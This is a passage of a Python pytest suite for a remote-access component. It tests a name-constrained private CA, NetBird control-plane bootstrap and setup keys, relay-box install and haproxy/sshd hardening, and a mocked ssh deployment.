"""Remote access (specs/DREAMFERENCE_RAGON_REMOTE_ACCESS.md).

The node's CA, the control plane, the box, the tunnel, the node's own peer, enrolment by code, and
the commands that tie them.

Nothing here reaches a real box, Docker, systemd, sudo or the network: every class's seam (`_run`,
`_request`, `_download`, `_run_root`) is replaced. `openssl` runs for real where noted, inside the
test's own HOME, because the argv is the thing worth testing there.
"""

import base64
import contextlib
import datetime
import hashlib
import io
import json
import os
import pathlib
import re
import shlex
import shutil
import socket
import ssl
import subprocess
import sys
import tarfile
import threading
import time
import urllib.error
import urllib.request
from concurrent.futures import Future, ThreadPoolExecutor

import pytest
from cryptography import x509
from cryptography.hazmat.primitives import serialization

from dreamference.node import NodeServiceFile
from dreamference.node.service_key import is_private_path
from dreamference.remote import (
    RemoteAccess,
    RemoteBox,
    RemoteCertificateAuthority,
    RemoteControlPlane,
    RemoteEnrolment,
    RemoteJoinScript,
    RemoteNodePeer,
    RemotePublicCertificate,
    RemoteSettings,
    RemoteTunnel,
    remote_settings,
)
from dreamference.remote.remote_box import REMOVED_MARK
from dreamference.remote.remote_hooks import RemoteHooks
from dreamference.remote.remote_settings import CLIENT_ARCHIVES, NODE_PEER_PREFIXES
from dreamference.remote.remote_unfinished_box import RemoteUnfinishedBox
from dreamference.vllm_server.model_gate_tls import CA_CERT, ModelGateTls

# A change of the relay box first looks at it over ssh.
pytestmark = pytest.mark.usefixtures("box_may_change")

NODE_ID = "7c1e0c7a-58a4-4b0c-9a7e-0d7a54f6b001"
BOX = "relay.example.org"
HOST_KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBoxHostKey root@box"

needs_openssl = pytest.mark.skipif(
    shutil.which("openssl") is None, reason="openssl is not installed"
)


def _done(argv, out="", code=0, err=""):
    return subprocess.CompletedProcess(argv, code, out, err)


# -- settings ---------------------------------------------------------------------------------------


REAL_PEER_INVENTORY = RemoteAccess._poll_peer_inventory
REAL_NODE_ENROL = RemoteNodePeer.enrol


def test_names_are_derived_from_the_node_id_and_the_box_name_never_an_address():
    assert RemoteSettings.node_peer_name(NODE_ID.upper()) == f"ragon-{NODE_ID}"
    assert RemoteSettings.overlay_name(NODE_ID) == f"ragon-{NODE_ID}.netbird.selfhosted"
    assert len(RemoteSettings.node_peer_name(NODE_ID)) <= 63, "one DNS label"
    assert RemoteSettings.management_url(BOX) == "https://relay.example.org:443"
    assert RemoteSettings.relay_address(BOX) == "rels://relay.example.org:33080"


def test_private_files_are_0600_in_a_0700_folder_and_remote_json_needs_a_box():
    path = RemoteSettings.write_private("admin-token", "nbp_secret\n")
    if os.name == "nt":
        from dreamference.node.service_key import is_private_path

        assert is_private_path(path) and is_private_path(RemoteSettings.folder())
    else:
        assert oct(path.stat().st_mode & 0o777) == "0o600"
        assert oct(RemoteSettings.folder().stat().st_mode & 0o777) == "0o700"
    assert RemoteSettings.read_private("admin-token") == "nbp_secret"
    assert RemoteSettings.read() is None
    RemoteSettings.write({"dns_name": BOX, "overlay_name": "x"})
    assert RemoteSettings.read()["dns_name"] == BOX


def test_a_private_write_that_fails_leaves_the_old_file_whole():
    """remote.json was truncated before the new text was written: a failed write lost the record."""
    RemoteSettings.write({"dns_name": BOX, "overlay_name": "x"})
    before = RemoteSettings.path("remote.json").read_text(encoding="utf-8")
    with pytest.raises(UnicodeEncodeError):
        RemoteSettings.write_private("remote.json", "\udc80")
    assert RemoteSettings.path("remote.json").read_text(encoding="utf-8") == before
    assert RemoteSettings.read()["dns_name"] == BOX
    assert sorted(p.name for p in RemoteSettings.folder().iterdir()) == ["remote.json"], (
        "no temporary file is left behind"
    )


def test_everything_from_netbird_is_pinned_by_digest():
    assert (
        "@sha256:" in remote_settings.SERVER_IMAGE
        and remote_settings.NETBIRD_VERSION in remote_settings.SERVER_IMAGE
    )
    for arch in ("amd64", "arm64"):
        assert "@sha256:" in remote_settings.RELAY_IMAGES[arch]
        assert len(remote_settings.RELAY_BINARY_SHA256[arch]) == 64
        assert len(remote_settings.CLIENT_ARCHIVES[arch]) == 64


# -- the CA -----------------------------------------------------------------------------------------


@needs_openssl
def test_the_ca_is_name_constrained_and_signs_only_what_it_may():
    assert RemoteCertificateAuthority.ensure(BOX)
    assert oct(RemoteCertificateAuthority.ca_key().stat().st_mode & 0o777) == "0o600"
    ca = x509.load_pem_x509_certificate(RemoteCertificateAuthority.ca_certificate().read_bytes())
    constraints = ca.extensions.get_extension_for_class(x509.NameConstraints)
    assert constraints.critical
    assert [n.value for n in constraints.value.permitted_subtrees] == [BOX]
    assert ca.extensions.get_extension_for_class(x509.BasicConstraints).value.path_length == 0
    assert RemoteCertificateAuthority.permits(BOX)
    assert RemoteCertificateAuthority.permits("mgmt." + BOX), "a name under the box's is permitted"
    assert not RemoteCertificateAuthority.permits("other.example.org")
    issued = RemoteCertificateAuthority.issue("control-plane", [BOX])
    assert issued is not None
    certificate, key = issued
    verified = subprocess.run(
        [
            "openssl",
            "verify",
            "-CAfile",
            str(RemoteCertificateAuthority.ca_certificate()),
            str(certificate),
        ],
        capture_output=True,
        text=True,
        encoding="utf-8",
    )
    assert verified.returncode == 0, verified.stderr
    assert oct(key.stat().st_mode & 0o777) == "0o600"
    expiry = RemoteCertificateAuthority.expiry(certificate)
    assert expiry is not None and 800 < (expiry.timestamp() - time.time()) / 86400 < 830


@needs_openssl
def test_a_certificate_for_the_overlay_name_is_kept_until_it_is_due():
    name = "ragon-1.netbird.selfhosted"
    assert RemoteCertificateAuthority.ensure(BOX)
    first = RemoteCertificateAuthority.ensure_certificate("matrix", [name])
    assert first is not None
    before = first[0].read_text(encoding="utf-8")
    assert RemoteCertificateAuthority.ensure_certificate("matrix", [name]) == first
    assert first[0].read_text(encoding="utf-8") == before, "a valid certificate is not re-issued"
    RemoteCertificateAuthority.ensure_certificate("matrix", [name], renew_before_days=10000)
    assert first[0].read_text(encoding="utf-8") != before, "one due for renewal is"


@needs_openssl
def test_a_reissue_that_cannot_be_signed_keeps_the_old_key_and_certificate(monkeypatch):
    RemoteCertificateAuthority.ensure(BOX)
    certificate, key = RemoteCertificateAuthority.issue("control-plane", [BOX])
    before = (certificate.read_bytes(), key.read_bytes())
    real = RemoteCertificateAuthority._run.__func__

    def run(cls, argv, input_text=None):
        if argv[1] == "x509":
            return subprocess.CompletedProcess(argv, 1, "", "unable to load CA private key")
        return real(cls, argv, input_text)

    monkeypatch.setattr(RemoteCertificateAuthority, "_run", classmethod(run))
    assert RemoteCertificateAuthority.issue("control-plane", [BOX]) is None
    assert (certificate.read_bytes(), key.read_bytes()) == before, "the pair still matches"


@needs_openssl
def test_a_certificate_outside_the_constraints_does_not_verify():
    RemoteCertificateAuthority.ensure(BOX)
    certificate, _ = RemoteCertificateAuthority.issue("stray", ["www.bank.example"])
    verified = subprocess.run(
        [
            "openssl",
            "verify",
            "-CAfile",
            str(RemoteCertificateAuthority.ca_certificate()),
            str(certificate),
        ],
        capture_output=True,
        text=True,
        encoding="utf-8",
    )
    assert (
        verified.returncode != 0
        and "permitted subtree violation" in verified.stdout + verified.stderr
    )


def _wide_constraints(cls, _names):
    return "critical,permitted;DNS:example.org,permitted;DNS:netbird.selfhosted"


def _make_wide_ca(monkeypatch, names):
    with monkeypatch.context() as wide:
        wide.setattr(RemoteCertificateAuthority, "constraints", classmethod(_wide_constraints))
        assert RemoteCertificateAuthority.ensure(names)


@needs_openssl
def test_the_wide_ca_report_fires_on_an_old_ca_and_not_on_a_new_one(monkeypatch):
    assert not RemoteCertificateAuthority.is_wide([BOX]), "no CA, nothing to report"
    _make_wide_ca(monkeypatch, [BOX])
    assert RemoteCertificateAuthority.is_wide([BOX])
    assert f"ragon-admin remote setup {BOX} --narrow-ca" in RemoteCertificateAuthority.wide_notice(
        BOX
    )


@needs_openssl
def test_a_narrow_ca_is_not_wide_in_any_order_or_case():
    assert RemoteCertificateAuthority.ensure([BOX, "edge.example.org"])
    assert not RemoteCertificateAuthority.is_wide(["EDGE.example.org", BOX])
    assert RemoteCertificateAuthority.is_wide([BOX])


def _permitted(path):
    ca = x509.load_pem_x509_certificate(pathlib.Path(path).read_bytes())
    constraints = ca.extensions.get_extension_for_class(x509.NameConstraints).value
    return [n.value for n in constraints.permitted_subtrees or [] if isinstance(n, x509.DNSName)]


@needs_openssl
def test_rotating_narrows_the_ca_keeps_the_key_private_and_the_leaf_chains_to_it(monkeypatch):
    _make_wide_ca(monkeypatch, [BOX])
    old_key = RemoteCertificateAuthority.ca_key().read_bytes()
    assert RemoteCertificateAuthority.rotate([BOX])
    assert _permitted(RemoteCertificateAuthority.ca_certificate()) == [BOX]
    assert RemoteCertificateAuthority.ca_key().read_bytes() != old_key
    assert not RemoteCertificateAuthority.is_wide([BOX])
    folder = RemoteCertificateAuthority.ca_key().parent
    if os.name == "nt":  # chmod is a no-op on NTFS: the owner-only ACL is the check there
        assert is_private_path(RemoteCertificateAuthority.ca_key())
        assert is_private_path(folder)
    else:
        assert oct(RemoteCertificateAuthority.ca_key().stat().st_mode & 0o777) == "0o600"
        assert oct(folder.stat().st_mode & 0o777) == "0o700"
    assert not [p for p in folder.iterdir() if p.suffix == ".new"]
    certificate, _ = RemoteCertificateAuthority.issue("control-plane", [BOX])
    verified = subprocess.run(
        [
            "openssl",
            "verify",
            "-CAfile",
            str(RemoteCertificateAuthority.ca_certificate()),
            str(certificate),
        ],
        capture_output=True,
        text=True,
        encoding="utf-8",
    )
    assert verified.returncode == 0, verified.stdout + verified.stderr


@needs_openssl
def test_a_rotation_that_cannot_be_made_keeps_the_old_pair_and_leaves_nothing(monkeypatch):
    _make_wide_ca(monkeypatch, [BOX])
    before = (
        RemoteCertificateAuthority.ca_certificate().read_bytes(),
        RemoteCertificateAuthority.ca_key().read_bytes(),
    )
    monkeypatch.setattr(
        RemoteCertificateAuthority,
        "_make",
        classmethod(lambda cls, hosts, key, certificate: (key.write_text("half"), False)[1]),
    )
    assert not RemoteCertificateAuthority.rotate([BOX])
    assert (
        RemoteCertificateAuthority.ca_certificate().read_bytes(),
        RemoteCertificateAuthority.ca_key().read_bytes(),
    ) == before
    assert not list(RemoteCertificateAuthority.ca_key().parent.glob("*.new"))


@needs_openssl
def test_an_interrupted_rotation_never_leaves_a_key_without_its_certificate(monkeypatch):
    # Killed before the key moved: both new files sit beside the untouched old pair.
    _make_wide_ca(monkeypatch, [BOX])
    folder = RemoteCertificateAuthority.ca_key().parent
    before = (
        RemoteCertificateAuthority.ca_certificate().read_bytes(),
        RemoteCertificateAuthority.ca_key().read_bytes(),
    )
    (folder / "ca.key.new").write_text("half")
    (folder / "ca.crt.new").write_text("half")
    assert RemoteCertificateAuthority.ensure([BOX])
    assert not list(folder.glob("*.new"))
    assert (
        RemoteCertificateAuthority.ca_certificate().read_bytes(),
        RemoteCertificateAuthority.ca_key().read_bytes(),
    ) == before

    # Killed between the two moves: the new key is in place, its certificate still `.new`.
    narrow_key, narrow_certificate = folder / "narrow.key", folder / "narrow.crt"
    assert RemoteCertificateAuthority._make([BOX], narrow_key, narrow_certificate)
    narrow_key.replace(RemoteCertificateAuthority.ca_key())
    narrow_certificate.replace(folder / "ca.crt.new")
    assert not RemoteCertificateAuthority._pair_matches(
        RemoteCertificateAuthority.ca_certificate(), RemoteCertificateAuthority.ca_key()
    ), "the torn state"
    assert RemoteCertificateAuthority.ensure([BOX])
    assert RemoteCertificateAuthority._pair_matches(
        RemoteCertificateAuthority.ca_certificate(), RemoteCertificateAuthority.ca_key()
    )
    assert not list(folder.glob("*.new"))
    assert not RemoteCertificateAuthority.is_wide([BOX])

    # A stray new certificate that is not the key's is dropped, never moved in.
    stray_key, stray_certificate = folder / "stray.key", folder / "stray.crt"
    assert RemoteCertificateAuthority._make([BOX], stray_key, stray_certificate)
    stray_certificate.replace(folder / "ca.crt.new")
    stray_key.unlink()
    assert RemoteCertificateAuthority.rotate([BOX])
    assert RemoteCertificateAuthority._pair_matches(
        RemoteCertificateAuthority.ca_certificate(), RemoteCertificateAuthority.ca_key()
    )
    assert not list(folder.glob("*.new"))


def test_an_existing_ca_is_kept(monkeypatch):
    RemoteCertificateAuthority.ca_key().parent.mkdir(parents=True)
    RemoteCertificateAuthority.ca_key().write_text("key", encoding="utf-8")
    RemoteCertificateAuthority.ca_certificate().write_text("cert", encoding="utf-8")
    monkeypatch.setattr(
        RemoteCertificateAuthority,
        "_run",
        classmethod(lambda cls, argv, input_text=None: pytest.fail("openssl ran")),
    )
    assert RemoteCertificateAuthority.ensure("another.example.org")


@needs_openssl
def test_the_cas_folders_are_private_and_names_compare_as_dns_names_do():
    assert RemoteCertificateAuthority.ensure(BOX)
    certificate, _ = RemoteCertificateAuthority.issue("control-plane", [BOX])
    for folder in (RemoteCertificateAuthority.ca_key().parent, certificate.parent):
        assert oct(folder.stat().st_mode & 0o777) == "0o700", folder.name

    def text(path):
        argv = ["openssl", "x509", "-in", str(path), "-noout", "-text"]
        return subprocess.run(argv, capture_output=True, text=True).stdout

    assert re.search(
        r"Key Usage: critical\s+Certificate Sign, CRL Sign",
        text(RemoteCertificateAuthority.ca_certificate()),
    )
    assert re.search(r"Basic Constraints: critical\s+CA:FALSE", text(certificate))
    assert RemoteCertificateAuthority.permits(BOX.upper())
    assert RemoteCertificateAuthority.permits(BOX + ".")
    assert not RemoteCertificateAuthority.permits("not" + BOX), "a suffix is not a subdomain"
    assert RemoteCertificateAuthority.expiry(certificate).tzinfo is datetime.UTC


def _openssl_says(monkeypatch, out, code=0):
    calls = []

    def run(cls, argv, input_text=None):
        calls.append(argv)
        return _done(argv, out, code, "openssl failed" if code else "")

    monkeypatch.setattr(RemoteCertificateAuthority, "_run", classmethod(run))
    return calls


def _ca_with(monkeypatch, subtrees):
    """A CA whose name constraints are `subtrees` (or no CA when None), read from a real file."""
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.asymmetric import ec

    key = ec.generate_private_key(ec.SECP256R1())
    name = x509.Name([x509.NameAttribute(x509.NameOID.COMMON_NAME, "ca")])
    now = datetime.datetime.now(datetime.UTC)
    builder = (
        x509.CertificateBuilder()
        .subject_name(name)
        .issuer_name(name)
        .public_key(key.public_key())
        .serial_number(1)
        .not_valid_before(now)
        .not_valid_after(now + datetime.timedelta(days=1))
        .add_extension(x509.BasicConstraints(ca=True, path_length=0), critical=True)
    )
    if subtrees is not None:
        builder = builder.add_extension(
            x509.NameConstraints(permitted_subtrees=subtrees, excluded_subtrees=None), critical=True
        )
    path = pathlib.Path(os.environ.get("TMPDIR", "/tmp")) / f"ca-{os.getpid()}-{id(subtrees)}.pem"
    path.write_bytes(builder.sign(key, hashes.SHA256()).public_bytes(serialization.Encoding.PEM))
    monkeypatch.setattr(RemoteCertificateAuthority, "ca_certificate", classmethod(lambda cls: path))
    return path


def test_permits_reads_only_the_dns_entries_of_a_ca_openssl_could_read(monkeypatch, tmp_path):
    monkeypatch.setenv("TMPDIR", str(tmp_path))
    _ca_with(monkeypatch, [x509.DNSName(".example.org")])
    assert RemoteCertificateAuthority.permits("relay.example.org"), "a leading dot is a domain"
    _ca_with(monkeypatch, [x509.UniformResourceIdentifier(".example.org")])
    assert not RemoteCertificateAuthority.permits("relay.example.org"), "a URI is not a DNS name"
    monkeypatch.setattr(
        RemoteCertificateAuthority, "ca_certificate", classmethod(lambda cls: tmp_path / "none")
    )
    assert not RemoteCertificateAuthority.permits("relay.example.org")


def test_a_failed_openssl_run_is_a_failure_not_a_ca_or_a_date(monkeypatch):
    calls = _openssl_says(monkeypatch, "notAfter=Jan  1 00:00:00 2030 GMT", code=1)
    assert RemoteCertificateAuthority.expiry(pathlib.Path("leaf.crt")) is None
    assert not RemoteCertificateAuthority.ensure(BOX)
    assert RemoteCertificateAuthority.issue("relay", [BOX]) is None
    calls.clear()
    RemoteCertificateAuthority.ca_certificate().write_text(
        "a certificate with no key", encoding="utf-8"
    )
    assert not RemoteCertificateAuthority.ensure(BOX) and calls[0][:3] == [
        "openssl",
        "ecparam",
        "-name",
    ]


# -- the control plane ------------------------------------------------------------------------------


def test_the_server_config_serves_tls_and_names_the_box_for_relay_and_stun():
    config = RemoteControlPlane.render_config(BOX, "s3cret", "S0VZ")
    assert 'exposedAddress: "https://relay.example.org:443"' in config
    assert 'certFile: "/nb/tls.crt"' in config and 'keyFile: "/nb/tls.key"' in config
    assert (
        '"rels://relay.example.org:33080"' in config and '"stun:relay.example.org:3478"' in config
    )
    assert config.count('"s3cret"') == 2
    assert "disableAnonymousMetrics: true" in config
    # Fixed before the first start: a key made at each start loses the tokens at the next restart.
    assert 'encryptionKey: "S0VZ"' in config
    for digit_run in ("100.", "192.168", "10.0."):
        assert digit_run not in config, "no address literal"


def _geolocation_files():
    data = RemoteSettings.path("server", "data")
    data.mkdir(parents=True, exist_ok=True)
    (data / "GeoLite2-City_20150911.mmdb").write_bytes(b"mmdb")
    (data / "geonames_20150911.db").write_bytes(b"db")


def test_the_container_is_on_loopback_pinned_and_bounded(monkeypatch):
    calls = []
    monkeypatch.setattr(
        RemoteControlPlane,
        "_run",
        classmethod(lambda cls, argv, timeout=300: calls.append(argv) or _done(argv)),
    )
    _geolocation_files()
    assert RemoteControlPlane.start()
    assert sum(argv[:2] == ["docker", "run"] for argv in calls) == 1, (
        "no fetch when the files are there"
    )
    run = next(argv for argv in calls if argv[:2] == ["docker", "run"])
    assert run[:3] == ["docker", "run", "-d"] and remote_settings.SERVER_IMAGE in run
    # On an internal network, published nowhere: the loopback proxy is the only way in.
    assert run[run.index("--network") + 1] == "dreamference-remote" and "-p" not in run
    assert "NB_SETUP_PAT_ENABLED=true" not in run and "--memory" in run
    assert run[-2:] == ["--config", "/nb/config.yaml"]
    assert ["systemctl", "--user", "enable", "--now", "ragon-remote-control.socket"] in calls
    units = RemoteControlPlane.proxy_units()
    assert "ListenStream=127.0.0.1:33443" in units["ragon-remote-control.socket"]
    assert "systemd-socket-proxyd 172.31.232.10:443" in units["ragon-remote-control.service"]
    # Only the start that creates the owner may hand out a token.
    assert "NB_SETUP_PAT_ENABLED=true" in RemoteControlPlane.run_command(setup_pat=True)


def test_bootstrap_makes_a_one_day_token_then_a_year_token(monkeypatch):
    requests = []

    def fake(cls, dns_name, method, path, body=None, token=None):
        requests.append((method, path, body, token))
        if path == "/api/setup":
            return 200, {
                "personal_access_token": "nbp_day",
                "user_id": "u1",
                "email": body["email"],
            }
        if path == "/api/users/u1/tokens":
            return 200, {"plain_token": "nbp_year"}
        return 404, {}

    monkeypatch.setattr(RemoteControlPlane, "_request", classmethod(fake))
    assert RemoteControlPlane.bootstrap(BOX, f"ragon-{NODE_ID}") == "nbp_year"
    setup = requests[0][2]
    assert (
        setup["create_pat"] is True
        and setup["pat_expire_in"] == 1
        and setup["email"].endswith(".invalid")
    )
    assert requests[1][2]["expires_in"] == 365 and requests[1][3] == "nbp_day"
    # The owner's password is the way back if the token is ever lost: kept, private.
    assert RemoteSettings.read_private("owner-password") == setup["password"]
    if os.name == "nt":
        from dreamference.node.service_key import is_private_path

        assert is_private_path(RemoteSettings.path("owner-password"))
    else:
        assert oct(RemoteSettings.path("owner-password").stat().st_mode & 0o777) == "0o600"


def test_the_ca_scope_is_the_parent_of_the_box_name_unless_set():
    assert RemoteSettings.default_ca_scope("remote.dreamference.ai") == "dreamference.ai"
    assert RemoteSettings.default_ca_scope("dreamference.ai") == "dreamference.ai"
    assert RemoteSettings.in_scope("remote.dreamference.ai", "dreamference.ai")
    assert not RemoteSettings.in_scope("remote.dreamference.ai.evil.org", "dreamference.ai")
    assert RemoteCertificateAuthority.constraints(
        ["remote.dreamference.ai", "relay.dreamference.ai"]
    ) == ("critical,permitted;DNS:remote.dreamference.ai,permitted;DNS:relay.dreamference.ai")
    assert RemoteCertificateAuthority.hosts(["Remote.X.org.", "remote.x.org", ""]) == [
        "remote.x.org"
    ]


def test_a_box_outside_the_given_scope_is_refused(seams, capsys):
    assert RemoteAccess.setup("remote.dreamference.ai", yes=True, ca_scope="example.org") == 2
    assert "not under the CA scope example.org" in capsys.readouterr().out
    assert seams == []


def test_a_set_up_control_plane_never_starts_with_the_setup_token_allowed(seams, monkeypatch):
    RemoteSettings.write_private("admin-token", "nbp_old\n")
    monkeypatch.setattr(
        RemoteControlPlane, "wait_ready", classmethod(lambda cls, d, seconds=120: False)
    )
    monkeypatch.setattr(
        RemoteControlPlane, "renew_token", classmethod(lambda cls, d, t, user_id=None: "nbp_new")
    )
    assert RemoteAccess.setup(BOX, yes=True) == 0
    assert [entry[1] for entry in seams if entry[0] == "start"] == [False]
    assert RemoteSettings.read_private("admin-token") == "nbp_new"


def test_the_setup_token_start_waits_for_a_live_tunnel_to_stop(seams, monkeypatch):
    # A store lost while the tunnel still runs: `/api/setup` must not be reachable through the box.
    monkeypatch.setattr(RemoteTunnel, "state", classmethod(lambda cls: "active"))
    monkeypatch.setattr(
        RemoteTunnel, "stop", classmethod(lambda cls: seams.append(("tunnel-stop",)) or True)
    )
    assert RemoteAccess.setup(BOX, yes=True) == 0
    order = [entry[0] if entry[0] != "start" else ("start", entry[1]) for entry in seams]
    assert order.index("tunnel-stop") < order.index(("start", True)) < order.index("tunnel")


def test_a_tunnel_that_will_not_stop_keeps_the_setup_token_off(seams, monkeypatch, capsys):
    monkeypatch.setattr(RemoteTunnel, "state", classmethod(lambda cls: "active"))
    monkeypatch.setattr(RemoteTunnel, "stop", classmethod(lambda cls: False))
    assert RemoteAccess.setup(BOX, yes=True) != 0
    assert ("start", True) not in seams
    assert "the tunnel would not stop" in capsys.readouterr().out


def test_a_set_up_control_plane_leaves_the_tunnel_running(seams, monkeypatch):
    RemoteSettings.write_private("admin-token", "nbp_old\n")
    monkeypatch.setattr(
        RemoteControlPlane, "wait_ready", classmethod(lambda cls, d, seconds=120: False)
    )
    monkeypatch.setattr(
        RemoteControlPlane, "renew_token", classmethod(lambda cls, d, t, user_id=None: "nbp_new")
    )
    monkeypatch.setattr(RemoteTunnel, "state", classmethod(lambda cls: "active"))
    monkeypatch.setattr(RemoteTunnel, "stop", classmethod(lambda cls: pytest.fail("stopped")))
    assert RemoteAccess.setup(BOX, yes=True) == 0


def test_stop_stops_the_unit_and_keeps_it_enabled(monkeypatch):
    calls = []
    monkeypatch.setattr(
        RemoteTunnel, "_run", classmethod(lambda cls, argv: calls.append(argv) or _done(argv))
    )
    assert RemoteTunnel.stop()
    assert calls == [["systemctl", "--user", "stop", "ragon-remote-tunnel.service"]]


def test_a_setup_key_is_one_off_one_use_ten_minutes(monkeypatch):
    seen = {}

    def fake(cls, dns_name, method, path, body=None, token=None):
        seen.update(body=body, token=token, path=path)
        return 200, {"key": "A1B2"}

    monkeypatch.setattr(RemoteControlPlane, "_request", classmethod(fake))
    assert RemoteControlPlane.setup_key(BOX, "tok", "client laptop") == "A1B2"
    assert seen["path"] == "/api/setup-keys" and seen["token"] == "tok"
    assert seen["body"] | {} == {
        "name": "client laptop",
        "type": "one-off",
        "expires_in": 600,
        "auto_groups": [],
        "usage_limit": 1,
        "ephemeral": False,
    }
    RemoteControlPlane.setup_key(BOX, "tok", "bundle file", ephemeral=True)
    assert seen["body"]["ephemeral"] is True and seen["body"]["usage_limit"] == 1


# -- the box ----------------------------------------------------------------------------------------


def test_haproxy_passes_only_the_boxs_own_name_to_the_tunnel():
    config = RemoteBox.haproxy_config(BOX)
    assert "mode tcp" in config and "    bind :443\n    bind :::443 v6only\n" in config
    assert "    user haproxy" in config and "    group haproxy" in config, (
        "haproxy drops root after binding"
    )
    assert "use_backend node if { req.ssl_sni -i relay.example.org }" in config
    assert "server tunnel 127.0.0.1:8443" in config
    assert "default_backend refuse" in config and "tcp-request content reject" in config
    assert "mode http" not in config and "ssl crt" not in config, (
        "TLS is never terminated on the box"
    )


@pytest.mark.skipif(
    sys.platform == "win32", reason="Linux relay box scripts are validated with POSIX bash -n"
)
@pytest.mark.parametrize("script", ["install", "remove"])
def test_the_box_scripts_are_valid_bash(script, tmp_path):
    text = (
        RemoteBox.install_script("amd64", "apt", "/tmp/ragon-remote-stage-x")
        if script == "install"
        else RemoteBox.remove_script()
    )
    path = tmp_path / "s.sh"
    path.write_text(text, encoding="utf-8")
    assert subprocess.run(["bash", "-n", str(path)], capture_output=True).returncode == 0


def test_the_install_script_checks_the_binary_and_records_what_it_added():
    text = RemoteBox.install_script("arm64", "dnf", "/tmp/ragon-remote-stage-x")
    assert (
        f"echo '{remote_settings.RELAY_BINARY_SHA256['arm64']}  '" in text
        and "sha256sum -c" in text
    )
    assert text.index("sha256sum -c") < text.index('install -m 0755 "$stage"/netbird-relay')
    assert "dnf install -y -q haproxy" in text and "apt-get" not in text
    assert "haproxy=installed" in text and "firewall=ufw" in text
    assert "sshd -t" in text and "AllowTcpForwarding" not in text, "the drop-in is a staged file"
    assert (
        text.index("global_before=") < text.index("sshd-tunnel.conf") < text.index("global_after=")
    )
    assert "docker" not in text


@pytest.mark.skipif(
    sys.platform == "win32", reason="executes Linux relay box POSIX sh install snippet"
)
def test_a_rerun_keeps_haproxy_recorded_as_installed_by_us(tmp_path):
    """Found on the real box.

    `setup` after `--box-only` rewrote the manifest as `haproxy=present`, so `remove` would have
    left the package it installed.
    """
    text = RemoteBox.install_script("amd64", "apt", "/tmp/ragon-remote-stage-x")
    start = text.index("manifest=")
    block = text[start : text.index("fi\n", start) + 3].replace(
        remote_settings.BOX_RELAY_DIR, str(tmp_path)
    )
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    for name, body in {"apt-get": "exit 0", "haproxy": "exit 0"}.items():
        (bin_dir / name).write_text(f"#!/bin/sh\n{body}\n", encoding="utf-8")
        (bin_dir / name).chmod(0o755)
    manifest = tmp_path / "MANIFEST"

    def run(with_haproxy: bool) -> str:
        # The stub apt-get comes first on PATH either way: the real one never runs.
        script = block if with_haproxy else block.replace("command -v haproxy", "false")
        subprocess.run(
            ["bash", "-euc", script], env={"PATH": f"{bin_dir}:/usr/bin:/bin"}, check=True
        )
        return manifest.read_text(encoding="utf-8")

    assert run(with_haproxy=False) == "haproxy=installed\n"
    assert run(with_haproxy=True) == "haproxy=installed\n", "the second run keeps it ours"
    manifest.write_text("", encoding="utf-8")
    assert run(with_haproxy=True) == "haproxy=present\n", (
        "a haproxy found on a fresh box is the owner's"
    )


def test_the_tunnel_account_may_only_listen_on_the_boxs_loopback():
    line = RemoteTunnel.authorized_line("ssh-ed25519 AAAA ragon-remote-tunnel")
    assert line.startswith(
        'restrict,port-forwarding,permitlisten="127.0.0.1:8443",command="/usr/sbin/nologin" '
    )
    drop_in = RemoteBox.sshd_drop_in()
    assert "Match User ragon-tunnel" in drop_in and "AllowTcpForwarding remote" in drop_in
    assert "GatewayPorts no" in drop_in and "PermitTTY no" in drop_in


def test_probe_reads_the_boxs_facts(monkeypatch):
    out = f"arch=x86_64\nroot=yes\npackages=apt\nhost_key={HOST_KEY}\n"
    monkeypatch.setattr(
        RemoteBox,
        "_run",
        classmethod(lambda cls, argv, input_bytes=None, timeout=600: _done(argv, out)),
    )
    facts = RemoteBox.probe(BOX)
    assert facts == {"arch": "amd64", "root": "yes", "packages": "apt", "host_key": HOST_KEY}


def test_a_relay_binary_with_the_wrong_digest_is_never_sent(monkeypatch):
    calls = []

    def fake(cls, argv, input_bytes=None, timeout=600):
        calls.append(argv)
        if argv[:2] == ["docker", "create"]:
            return _done(argv, "c0ffee\n")
        if argv[:2] == ["docker", "cp"]:
            pathlib.Path(argv[3]).write_bytes(b"not the relay")
        return _done(argv)

    monkeypatch.setattr(RemoteBox, "_run", classmethod(fake))
    cert = RemoteSettings.write_private("certs/relay.crt", "c")
    assert not RemoteBox.deploy(BOX, "amd64", "apt", "s", cert, cert, "ssh-ed25519 AAAA t")
    assert not any(argv[0] == "ssh" for argv in calls)
    assert ["docker", "rm", "c0ffee"] in calls, "the scratch container is removed"


def test_deploy_copies_one_archive_then_runs_one_root_script(monkeypatch):
    calls = []
    binary = b"\x7fELF relay"
    monkeypatch.setitem(
        remote_settings.RELAY_BINARY_SHA256, "amd64", hashlib.sha256(binary).hexdigest()
    )
    monkeypatch.setitem(
        __import__("dreamference.remote.remote_box", fromlist=["x"]).RELAY_BINARY_SHA256,
        "amd64",
        hashlib.sha256(binary).hexdigest(),
    )

    def fake(cls, argv, input_bytes=None, timeout=600):
        calls.append((argv, input_bytes))
        if argv[:2] == ["docker", "create"]:
            return _done(argv, "c0ffee\n")
        if argv[:2] == ["docker", "cp"]:
            pathlib.Path(argv[3]).write_bytes(binary)
        if argv[0] == "ssh" and input_bytes and input_bytes.startswith(b"set -eu"):
            return _done(argv, "ragon-box-ready\n")
        return _done(argv)

    monkeypatch.setattr(RemoteBox, "_run", classmethod(fake))
    cert = RemoteSettings.write_private("certs/relay.crt", "CERT")
    key = RemoteSettings.write_private("certs/relay.key", "KEY")
    assert RemoteBox.deploy(BOX, "amd64", "apt", "s3cret", cert, key, "ssh-ed25519 AAAA t")
    ssh_calls = [(argv, data) for argv, data in calls if argv[0] == "ssh"]
    assert len(ssh_calls) == 2
    copy, install = ssh_calls
    assert (
        copy[0][:5] == ["ssh", "-o", "BatchMode=yes", "-o", "ConnectTimeout=20"]
        and copy[0][5] == BOX
    )
    folder = _private_stage(copy[0][6])
    assert f"tar -xzf {folder}/stage.tgz " in install[1].decode()
    assert f"rm -rf {folder}" in install[1].decode()
    with tarfile.open(fileobj=io.BytesIO(copy[1]), mode="r:gz") as archive:
        names = set(archive.getnames())
        assert archive.extractfile("relay.env").read() == b"NB_AUTH_SECRET=s3cret\n"
        assert archive.extractfile("netbird-relay").read() == binary
        assert all(member.mode == 0o600 for member in archive.getmembers())
    assert names == {
        "netbird-relay",
        "relay.crt",
        "relay.key",
        "relay.env",
        "haproxy.cfg",
        "ragon-relay.service",
